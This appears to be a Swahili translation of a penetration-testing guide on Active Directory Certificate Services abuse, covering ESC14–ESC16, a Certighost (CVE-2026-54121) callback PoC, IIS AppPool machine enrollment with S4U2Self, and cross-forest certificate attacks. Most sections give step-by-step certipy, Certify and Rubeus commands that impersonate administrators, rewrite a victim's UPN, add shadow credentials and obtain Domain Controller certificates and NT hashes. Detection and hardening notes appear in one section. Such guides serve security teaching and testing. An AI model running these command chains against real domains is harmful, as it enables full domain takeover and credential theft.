ESC14 inahusu udhaifu unaotokana na "ulinganishaji dhaifu wa cheti ulio wazi", hasa kupitia matumizi mabaya au usanidi usio salama wa sifa ya `altSecurityIdentities` kwenye akaunti za watumiaji au kompyuta za Active Directory. Sifa hii yenye thamani nyingi huwawezesha wasimamizi kuhusisha wenyewe vyeti vya X.509 na akaunti ya AD kwa madhumuni ya uthibitishaji wa utambulisho. Zikiwekwa, ulinganishaji huu ulio wazi unaweza kuchukua nafasi ya utaratibu chaguomsingi wa kulinganisha vyeti, ambao kwa kawaida hutegemea UPN au majina ya DNS katika SAN ya cheti, au SID iliyopachikwa kwenye kiendelezi cha usalama cha `szOID_NTDS_CA_SECURITY_EXT`.

Ulinganishaji "dhaifu" hutokea wakati thamani ya mfuatano wa herufi inayotumiwa ndani ya sifa ya `altSecurityIdentities` kutambua cheti ni ya jumla mno, ni rahisi kukisiwa, hutegemea sehemu za cheti ambazo si za kipekee, au hutumia vipengele vya cheti vinavyoweza kughushiwa kwa urahisi. Ikiwa mshambuliaji anaweza kupata au kutengeneza cheti ambacho sifa zake zinalingana na ulinganishaji huo dhaifu ulio wazi wa akaunti yenye mamlaka, anaweza kutumia cheti hicho kuthibitisha utambulisho wake kama akaunti hiyo na kujifanya mmiliki wake.

Mifano ya mifuatano ya ulinganishaji ya `altSecurityIdentities` inayoweza kuwa dhaifu ni pamoja na:

- Kulinganisha kwa kutegemea tu Subject Common Name (CN) inayotumika kwa wengi: kwa mfano, `X509:<S>CN=SomeUser`. Mshambuliaji anaweza kupata cheti chenye CN hii kutoka chanzo kisicho salama sana.
- Kutumia Issuer Distinguished Names (DNs) au Subject DNs ambazo ni za jumla mno bila masharti ya ziada kama nambari mahususi ya mfuatano au kitambulisho cha ufunguo wa mhusika: kwa mfano, `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Kutumia mifumo mingine inayoweza kutabirika au vitambulisho visivyotegemea kriptografia ambavyo mshambuliaji anaweza kuviweka katika cheti anachoweza kupata kihalali au kughushi (ikiwa amedhibiti CA au amepata kiolezo chenye udhaifu kama ilivyo katika ESC1).

Sifa ya `altSecurityIdentities` inasaidia miundo mbalimbali ya ulinganishaji, kama vile:

- `X509:<I>IssuerDN<S>SubjectDN` (hulinganisha kwa kutumia Issuer DN na Subject DN kamili)
- `X509:<SKI>SubjectKeyIdentifier` (hulinganisha kwa kutumia thamani ya kiendelezi cha Subject Key Identifier cha cheti)
- `X509:<SR>SerialNumberBackedByIssuerDN` (hulinganisha kwa kutumia nambari ya mfuatano, huku Issuer DN ikitumika kwa njia isiyo ya moja kwa moja kuibainisha) - huu si muundo wa kawaida; kwa kawaida ni `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (hulinganisha kwa kutumia jina la RFC822, kwa kawaida anwani ya barua pepe, kutoka kwenye SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (hulinganisha kwa kutumia heshi ya SHA1 ya ufunguo wa umma ghafi wa cheti - kwa ujumla ni thabiti)

Usalama wa miunganisho hii hutegemea vitambulishi vilivyomo kwenye miunganisho hiyo. Microsoft huainisha miunganisho inayotegemea anwani za barua pepe au majina ya subject, ikiwa ni pamoja na `X509:<RFC822>`, kuwa **dhaifu**. Katika hali ya Full Enforcement, cheti kisicho na muunganisho imara hukataliwa; sasisho la usalama la Windows la Septemba 2025 liliondoa chaguo la kurudi kwenye hali ya Compatibility. Kwa hiyo, muunganisho dhaifu pekee si njia ya sasa inayotegemewa ya kujifanya mtu mwingine. Kagua kiwango halisi cha masasisho ya domain controller na tabia yake ya kuunganisha vyeti kabla ya kutathmini hali inayohusisha muunganisho dhaifu. Ruhusa ya kuandika kwenye `altSecurityIdentities` ni kidokezo tofauti: mshambuliaji mwenye cheti kinachoaminika kinachofaa anaweza kuongeza muunganisho **imara** wa moja kwa moja, kutegemea ruhusa zinazotumika na uthibitishaji wa cheti. Tazama [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) na [utafiti wa ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Kushindwa kwa uthibitishaji kwa kutumia cheti pia kunahitaji uchunguzi: akaunti lengwa iliyozimwa au nenosiri lililoisha muda wake linaweza kuzuia kuingia hata wakati cheti chenyewe bado ni halali.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Hali ya Matumizi Mabaya

ESC14 inalenga **miunganisho ya moja kwa moja ya vyeti** katika Active Directory (AD), hasa sifa ya `altSecurityIdentities`. Ikiwa sifa hii imewekwa (kwa makusudi au kwa sababu ya usanidi usio sahihi), washambuliaji wanaweza kujifanya kuwa wamiliki wa akaunti kwa kuwasilisha vyeti vinavyolingana na muunganisho huo.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Hali A: Mshambuliaji Anaweza Kuandika kwenye `altSecurityIdentities`

 **Sharti la awali**: Mshambuliaji ana ruhusa za kuandika kwenye sifa ya `altSecurityIdentities` ya akaunti lengwa au ruhusa ya kujipa uwezo huo kupitia mojawapo ya ruhusa zifuatazo kwenye kitu lengwa cha AD:  
- Ruhusa ya kuandika kwenye sifa `altSecurityIdentities`  
- Ruhusa ya kuandika kwenye sifa `Public-Information`  
- Ruhusa ya kuandika kwenye sifa (zote)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Mmiliki*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Hali B: Akaunti Lengwa Ina Muunganisho Dhaifu kupitia X509RFC822 (Barua Pepe)

- **Sharti la awali la kihistoria/linalotegemea mazingira**: Akaunti lengwa ina muunganisho dhaifu wa X509RFC822 katika `altSecurityIdentities`, mshambuliaji anaweza kuhariri sifa ya `mail` ya mwombaji wa cheti, na kiolezo kinachofaa kinajumuisha anwani hiyo ya barua pepe kwenye cheti cha uthibitishaji wa mteja bila muunganisho wa SID unaokinzana nayo. Uthibitishaji pia unahitaji mazingira ambayo bado yanakubali muunganisho huo dhaifu; Full Enforcement hukataa miunganisho ya vyeti inayotegemea muunganisho dhaifu pekee. Sifa ya `mail` inayoweza kuandikwa, peke yake, ni kidokezo tu.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Hali C: Akaunti Lengwa Ina Muunganisho wa X509IssuerSubject

- **Sharti la awali**: Akaunti lengwa ina muunganisho dhaifu wa moja kwa moja wa X509IssuerSubject katika `altSecurityIdentities`. Mshambuliaji anaweza kuweka sifa ya `cn` au `dNSHostName` ya utambulisho wa mhanga ili ilingane na subject ya muunganisho wa X509IssuerSubject wa akaunti lengwa. Kisha, mshambuliaji anaweza kuomba cheti kwa utambulisho wa mhanga na kutumia cheti hicho kujithibitisha kama akaunti lengwa.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Hali D: Akaunti Lengwa Ina Muunganisho wa X509SubjectOnly

- **Sharti la awali**: Mlengwa ana ulinganishaji wa wazi wa X509SubjectOnly ulio dhaifu katika `altSecurityIdentities`. Mshambuliaji anaweza kuweka sifa ya `cn` au `dNSHostName` kwa principal ya mwathiriwa ili ilingane na subject ya ulinganishaji wa X509SubjectOnly wa mlengwa. Kisha, mshambuliaji anaweza kujiandikisha kupata cheti akiwa kama mwathiriwa na kutumia cheti hicho kujithibitisha kama mlengwa.
### <span class="translation-source-anchor" id="concrete-operations"></span>hatua mahususi
#### <span class="translation-source-anchor" id="scenario-a"></span>Hali A

Omba cheti kwa kutumia kiolezo cha cheti `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Hifadhi na ubadilishe cheti

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Thibitisha utambulisho (kwa kutumia cheti)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Usafishaji (si lazima)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Kwa mbinu mahususi zaidi za mashambulizi katika hali mbalimbali za mashambulizi, tafadhali rejelea yafuatayo: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu Sera za Programu(CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Maelezo

[Utafiti wa awali wa ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) unaeleza jinsi sera za programu zinazowasilishwa katika ombi la kiolezo cha V1 zinavyoweza kuchukua nafasi ya Extended Key Usage iliyosanidiwa kwenye **CA inayotoa vyeti ambayo haijapewa kiraka**.<sup>[[15]](#references)</sup> Ili mbinu hii iweze kutumika, kinahitajika pia kiolezo kilichochapishwa kinachoruhusu uandikishaji, kinachoruhusu sifa zinazohitajika za mhusika/ombi, na kisichokuwa na sharti la kuzuia la idhini au saini. Haki za uandikishaji pekee hazithibitishi kwamba mbinu hii inaweza kutumiwa. Matumizi ya Certificate Request Agent yanaweza pia kutegemea kiolezo cha pili kinachofaa na vizuizi vya wakala wa uandikishaji; thibitisha hali ya kiraka cha CA na matokeo ya utoaji wa cheti kabla ya kudai kuwa njia hiyo inafanya kazi.

### <span class="translation-source-anchor" id="abuse-7"></span>Matumizi Mabaya

[Maelekezo ya Certipy kuhusu kupandisha marupurupu](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) yana mifano ya kina zaidi ya matumizi.<sup>[[14]](#references)</sup>


Amri ya Certipy ya `find` inaweza kusaidia kutambua violezo vya V1 vinavyoweza kuathiriwa na ESC15 ikiwa CA haijapewa kiraka.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Hali A: Kujifanya Mtumiaji Lengwa Moja kwa Moja kupitia Schannel

**Hatua ya 1: Omba cheti, ukiingiza Sera ya Programu ya "Client Authentication" na UPN ya mlengwa.** Mshambulizi `attacker@corp.local` anamlenga `administrator@corp.local` kwa kutumia kiolezo cha V1 cha "WebServer" (kinachomruhusu anayejiandikisha kubainisha subject).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Kiolezo cha V1 kilicho na udhaifu, chenye chaguo la "Anayejiandikisha huweka subject".
- `-application-policies 'Client Authentication'`: Huingiza OID `1.3.6.1.5.5.7.3.2` kwenye kiendelezi cha Application Policies cha CSR.
- `-upn 'administrator@corp.local'`: Huweka UPN kwenye SAN ili kuiga utambulisho.

**Hatua ya 2: Thibitisha utambulisho kupitia Schannel (LDAPS) kwa kutumia cheti kilichopatikana.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Hali B: Kujifanya Mtumiaji Mwingine kupitia PKINIT/Kerberos kwa Kutumia Vibaya Wakala wa Uandikishaji

**Hatua ya 1: Omba cheti kutoka kwa kiolezo cha V1 (chenye "Enrollee supplies subject"), ukiingiza Sera ya Programu ya "Certificate Request Agent".** Cheti hiki kinamwezesha mshambuliaji (`attacker@corp.local`) kuwa wakala wa uandikishaji. Hakuna UPN inayobainishwa kwa utambulisho wa mshambuliaji mwenyewe hapa, kwa kuwa lengo ni kupata uwezo wa wakala.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Huingiza OID `1.3.6.1.4.1.311.20.2.1`.

**Hatua ya 2: Tumia cheti cha "agent" kuomba cheti kwa niaba ya mtumiaji lengwa mwenye haki za juu.** Hii ni hatua inayofanana na ESC3, inayotumia cheti kutoka Hatua ya 1 kama cheti cha agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Hatua ya 3: Jithibitishe kama mtumiaji mwenye mapendeleo kwa kutumia cheti cha "kwa niaba ya".**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Kiendelezi cha Usalama Kimezimwa kwenye CA (kwa Ujumla)-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Maelezo

**ESC16 (Kupandisha Haki kupitia Kukosekana kwa Kiendelezi cha szOID_NTDS_CA_SECURITY_EXT)** inaelezea kuzimwa kwa kiendelezi cha SID cha **szOID_NTDS_CA_SECURITY_EXT** katika CA nzima. Hiki ni kiashiria cha usanidi, si uthibitisho kwamba cheti kinaweza kutumika kujithibitisha kama akaunti nyingine. Kujifanya kuwa akaunti nyingine pia kunahitaji udhibiti wa sifa au mapping ya akaunti husika, template ya uthibitishaji wa mteja inayoruhusu uandikishaji, na njia ya mapping ya cheti inayokubaliwa na domain controller au huduma inayotumika. KDC iliyosasishwa inayotumia Full Enforcement hukataa vyeti visivyo na kiendelezi cha SID isipokuwa vina strong mapping nyingine; utaratibu wa Kerberos unaotegemea UPN pekee hapa chini unatumika kwa KDC za zamani au zile zilizo katika compatibility mode ambazo bado zinakubali weak mapping. Tazama [mwongozo wa Microsoft kuhusu mapping ya vyeti na utekelezaji wake](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Unaweza pia kusoma makala hii ili kujifunza zaidi kuhusu kanuni hiyo kwa undani:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Matumizi Mabaya

Mfano ufuatao wa kihistoria wa Kerberos unaotegemea UPN pekee unatokana na [nyaraka za Certipy kuhusu ESC16](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Unahitaji KDC ambayo bado inakubali weak mapping inayotokana na utaratibu huo; `StrongCertificateBindingEnforcement=1` haitumiki tena kama njia ya kubatilisha mpangilio baada ya sasisho la usalama la Windows la Septemba 9, 2025.<sup>[[14]](#references)</sup>

Ili kubaini kama mazingira ya Active Directory Certificate Services (AD CS) yako katika hatari ya **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Hatua ya 1: Soma UPN ya awali ya akaunti ya mwathiriwa (Hiari - kwa ajili ya kurejesha).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Hatua ya 2: Sasisha UPN ya akaunti ya mwathiriwa iwe `sAMAccountName` ya msimamizi lengwa.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Hatua ya 3: (Ikihitajika) Pata taarifa za uthibitishaji za akaunti ya "mwathiriwa" (kwa mfano, kupitia Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Hatua ya 4: Omba cheti kama mtumiaji "victim" kutoka kwa kiolezo cha uthibitishaji wa mteja ambacho akaunti inaweza kujisajili nacho (k.m., "User") kwenye CA iliyosanidiwa kwa ESC16.** CA huacha kiendelezi cha usalama cha SID nje ya cheti kilichotolewa, lakini hilo pekee halitoshi kuunda ulinganishaji wa uthibitishaji unaoweza kutumika. Weka kigezo cha mazingira cha akiba ya vitambulisho vya Kerberos (amri ya shell):

```bash
export KRB5CCNAME=victim.ccache
```

Kisha omba cheti:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Hatua ya 5: Rejesha UPN ya akaunti ya "victim" katika hali yake ya awali.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Hatua ya 6: Kwenye KDC ya zamani au inayotumia hali ya uoanifu inayokubali ulinganishaji huu dhaifu, thibitisha utambulisho kama msimamizi aliyelengwa.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Ubadilishaji wa utambulisho kupitia mwito wa kurudi wa rogue LDAP/LSA chase (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Maelezo

**Certighost** hutumia vibaya **njia ya enrollment chase / callback ya AD CS** ambapo CA huamini sifa za ombi zilizotolewa na mwombaji ili kubaini utambulisho unaopaswa kuwekwa kwenye cheti kinachotolewa. Katika PoC iliyochapishwa, ombi lililotengenezwa linajumuisha:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: host/IP inayodhibitiwa na mshambuliaji ambayo CA itawasiliana nayo
- **`rmd`**: **jina la DNS la Domain Controller inayolengwa** ambalo utambulisho wake utaigwa

Ikiwa CA itafuata chase hiyo, itaunganisha kwa mshambuliaji kupitia **SMB/LSA (`445`)** na **LDAP (`389`)**. Mshambuliaji hutumia **akaunti halisi ya mashine** (kwa kawaida inayoundwa kupitia **`ms-DS-MachineAccountQuota`** ya chaguo-msingi) ili kikao cha callback kijithibitishe kama utambulisho halali wa domain, lakini huduma za rogue hurudisha sifa za utambulisho za **DC inayolengwa** badala yake:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Ikiwa CA **haifungamanishi kwa uthibitisho wa kriptografia utambulisho uliorudishwa na utambulisho uliothibitishwa katika callback**, inaweza kutoa cheti cha **Domain Controller** ingawa kikao kilijithibitisha kwa kutumia akaunti ya mashine inayodhibitiwa na mshambuliaji. Hii inafanya hitilafu hii iwe tofauti kimsingi na **Certifried**: badala ya kuandika upya sifa za AD kama vile `dNSHostName`, mshambuliaji **hubadilisha data ya utambulisho wakati CA inabaini utambulisho kupitia callback**.<sup>[[2]](#references)</sup>

**Masharti ya awali yanayohitajika:**

- **Vitambulisho vya domain** vyenye kiwango cha chini cha ruhusa
- Uwezo wa **kuunda au kutumia tena akaunti ya kompyuta**
- **CA** kuweza kufikia **port `389` na `445`** zinazodhibitiwa na mshambuliaji kupitia mtandao
- Njia ya ombi ya CA iliyo na udhaifu / ambayo haijapewa kiraka (sasisho la Microsoft la **Julai 14, 2026** liliongeza **uthibitishaji wa DC kwa `cdc`** pamoja na **ulinganishaji wa SID iliyobainishwa**)

Kisha **`.pfx`** inayopatikana inaweza kutumiwa kwa **PKINIT**, na kutoa **`.ccache`** na, katika mtiririko wa PoC iliyochapishwa, **hash ya NT ya DC inayolengwa**, ambayo kwa kawaida inatosha kwa **kudhibiti domain nzima**.

### <span class="translation-source-anchor" id="abuse-9"></span>Utumiaji mbaya

PoC iliyochapishwa huendesha mnyororo mzima kiotomatiki:<sup>[[1]](#references)</sup>

1. Unda au tumia tena **akaunti ya mashine** inayodhibitiwa na mshambuliaji.
2. Anzisha **listeners za rogue za LDAP na SMB/LSA** kwenye `389` na `445`.
3. Wasilisha ombi la cheti lenye sifa ya **`cdc`** inayodhibitiwa na mshambuliaji na sifa ya **`rmd`** inayolengwa.
4. Ruhusu CA ijithibitishe kwa listeners za rogue kwa kutumia akaunti ya mashine inayodhibitiwa, lakini jibu maombi ya kutafuta utambulisho kwa sifa za **DC inayolengwa**.
5. Pokea **cheti cha DC** kilichosainiwa na CA, kisha kitumie kwa **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Vigezo muhimu vya wakati wa utekelezaji kutoka kwenye PoC:

- `--listener <ip>`: chagua waziwazi IP ya callback inayotangazwa katika `cdc`
- `--computer-name <NAME$>`: tumia tena akaunti ya mashine iliyopo badala ya kuunda mpya

**Maelezo ya kiutendaji:**

- PoC inahitaji **root** kwa sababu inafungamana na **port zenye upendeleo** `389` na `445`.
- Ufanisi wa unyonyaji huu huandika **DC `.pfx`** na **Kerberos `.ccache`** kwenye mfumo wa karibu.
- Kwa sababu cheti kinahusishwa na **akaunti ya Domain Controller**, hatua zinazofuata zinaweza kujumuisha **uthibitishaji wa Kerberos kwa kutumia cheti**, **DCSync**, na kutumia tena **machine NT hash** iliyopatikana.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Usajili wa mashine kupitia IIS AppPool hadi Administrator wa host hiyo hiyo

Pool ya IIS inayoendeshwa kama `ApplicationPoolIdentity` hutumia **akaunti ya kompyuta** ya host yake kufikia rasilimali za mtandao. Kwa hiyo, utekelezaji wa msimbo kama `IIS AppPool\<POOL>` hubaki na upendeleo wa chini katika token ya ndani lakini unaweza kuwasilisha ombi la AD CS ambalo CA hulithibitisha kama `HOST$`; huu ni mpito wa utambulisho wa muunganisho unaotoka nje, si kujifanya mwenye token nyingine wala upandishaji wa upendeleo wa ndani wa mtindo wa Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Msururu huu unahitaji host ya IIS iliyojiunga na domain, Enterprise CA inayoweza kufikiwa kupitia RPC, template ya uthibitishaji wa mashine iliyochapishwa ambayo kompyuta ina haki za kujiandikisha kwayo, usaidizi wa PKINIT, na uwezo wa kufikia KDC/SMB. Utambulisho maalumu wa pool hubadilisha principal inayotumika kwa miunganisho inayotoka nje, kwa hiyo thibitisha kuwa pool inatumia `ApplicationPoolIdentity` kweli kabla ya kudhani kuwa inatumia `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Usajili kwa kutumia ufunguo unaodhibitiwa na mshambuliaji

Tengeneza jozi ya funguo na CSR mbali na seva ya IIS, na uhifadhi ufunguo binafsi. Wasilisha **CSR pekee** kutoka kwa worker iliyodukuliwa. [Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) huanzisha `CertificateAuthority.Request`, huweka `CertificateTemplate:Machine`, huita `ICertRequest::Submit`, na hurudisha cheti kilichotolewa. Tumia mfuatano wa usanidi wa CA `CAHOST\CA-NAME`; template ya kawaida ya `Machine` huunda subject kutoka AD, kwa hiyo data ya subject/SAN iliyotolewa na mwombaji haihitajiki.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Unganisha cheti kilichorudishwa na **ufunguo unaolingana uliohifadhiwa**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` hufanya kazi tu wakati Windows tayari inaweza kuhusisha cheti na ufunguo binafsi unaoweza kufikiwa; kwa faili tofauti za PEM, unda PKCS#12 moja kwa moja:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Tumia PFX kwa PKINIT na uhifadhi TGT ya kompyuta iliyorejeshwa katika muundo wa base64 badala ya kuiingiza mara moja:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self pamoja na ubadilishaji wa huduma kwenye host hiyo hiyo

S4U2Self huruhusu huduma kupata tiketi **kwa ajili yake yenyewe** iliyo na data ya uidhinishaji ya mtumiaji mwingine. Kwa kutumia TGT ya kompyuta, Rubeus inaweza kuomba tiketi hiyo kwa ajili ya mtumiaji mwenye mamlaka ya juu, kubadilisha jina la huduma katika KRB-CRED inayorejeshwa kuwa CIFS, na kuiingiza. Hii ndiyo mbinu ya msingi ya ndani ya “kujikasimu mamlaka mwenyewe”: haihitaji S4U2Proxy wala ingizo la `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Tiketi iliyobadilishwa inaweza kutumiwa tu na huduma zilizo kwenye **akaunti/ufunguo uleule wa kompyuta** (hapa, CIFS kwenye `HOST`). Si tiketi ya Administrator inayoweza kutumiwa tena kwenye mashine nyingine za domain. Pia, matokeo yaliyoonyeshwa ni ufikiaji wa SMB/mfumo wa faili wenye haki za juu kama Administrator; kupata mchakato wa ndani wa `NT AUTHORITY\SYSTEM` bado kunahitaji hatua tofauti ya utekelezaji wa mbali.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Ugunduzi na uimarishaji wa usalama

- Kwenye CA, linganisha matukio ya Certification Services **4886** (ombi limepokelewa) na **4887** (cheti kimetolewa) kwa maombi yasiyotarajiwa ya template ya `Machine` yanayofanywa na akaunti za seva za IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Kwenye DC, tukio **4768** linajumuisha sehemu za cheti wakati uthibitishaji wa awali kwa cheti unapotumiwa; toa tahadhari kuhusu maombi yasiyo ya kawaida ya PKINIT TGT kutoka kwa akaunti za seva za wavuti. Kisha chunguza maombi ya **4769** yanayohusisha utambulisho wenye haki za juu uliotumiwa kwa kujifanya mhusika mwingine na host ileile. Kwa kuwa Rubeus `/altservice` huandika upya jina la huduma katika KRB-CRED upande wa mteja, usihitaji jina la huduma kwenye 4769 upande wa DC liwe `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Tafuta dalili za `w3wp.exe` kufikia miisho ya RPC ya CA, kuundwa kwa faili za ASPX kusikotarajiwa, ufikiaji wa administrative shares uliothibitishwa kwa Kerberos, na shughuli za kutoa siri. Zuia ufikiaji wa CA RPC/KDC/SMB kutoka kwa seva za safu ya programu inapowezekana, na uondoe haki za kujiandikisha za kompyuta au template za uthibitishaji wa mashine ambazo hazihitajiki kiutendaji.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Jinsi Misitu Inavyoathiriwa kwa Kutumia Vyeti, Ikielezwa kwa Kauli ya Kutendwa

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Uvunjaji wa Forest Trusts kwa Kutumia CA Zilizoathiriwa

Usanidi wa **ujiandikishaji wa kuvuka mipaka ya misitu** hufanywa kuwa rahisi kiasi. **Cheti cha root CA** kutoka msitu wa rasilimali **huchapishwa katika misitu ya akaunti** na wasimamizi, na vyeti vya **enterprise CA** kutoka msitu wa rasilimali **huongezwa kwenye kontena za `NTAuthCertificates` na AIA katika kila msitu wa akaunti**. Ili kufafanua, mpangilio huu huipa **CA iliyo katika msitu wa rasilimali udhibiti kamili** juu ya misitu mingine yote ambayo inaisimamia PKI. Ikiwa CA hii **itaathiriwa na washambuliaji**, vyeti vya watumiaji wote katika misitu ya rasilimali na ya akaunti vinaweza **kughushiwa nao**, na hivyo kuvunja mpaka wa usalama wa msitu.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Haki za Kujiandikisha Zinazopewa Foreign Principals

Katika mazingira yenye misitu mingi, tahadhari inahitajika kuhusu Enterprise CA ambazo **huchapisha template za vyeti** zinazoruhusu **Authenticated Users au foreign principals** (watumiaji/vikundi kutoka nje ya msitu ambao Enterprise CA inamilikiwa nao) **haki za kujiandikisha na kuhariri**.\
Mtumiaji anapothibitisha utambulisho kupitia trust, **Authenticated Users SID** huongezwa kwenye token yake na AD. Hivyo, ikiwa domain ina Enterprise CA yenye template ambayo **inaruhusu Authenticated Users haki za kujiandikisha**, mtumiaji kutoka msitu tofauti anaweza **kujiandikisha katika template hiyo**. Vivyo hivyo, ikiwa **template inampa foreign principal haki za kujiandikisha moja kwa moja**, **uhusiano wa udhibiti wa ufikiaji unaovuka mipaka ya misitu huundwa kwa njia hiyo**, na kumwezesha principal kutoka msitu mmoja **kujiandikisha katika template ya msitu mwingine**.

Hali zote mbili husababisha **kuongezeka kwa eneo la kushambulia** kutoka forest moja hadi nyingine. Mipangilio ya kiolezo cha cheti inaweza kutumiwa vibaya na mshambuliaji kupata marupurupu ya ziada katika domain ya nje.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Hazina ya PoC ya aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
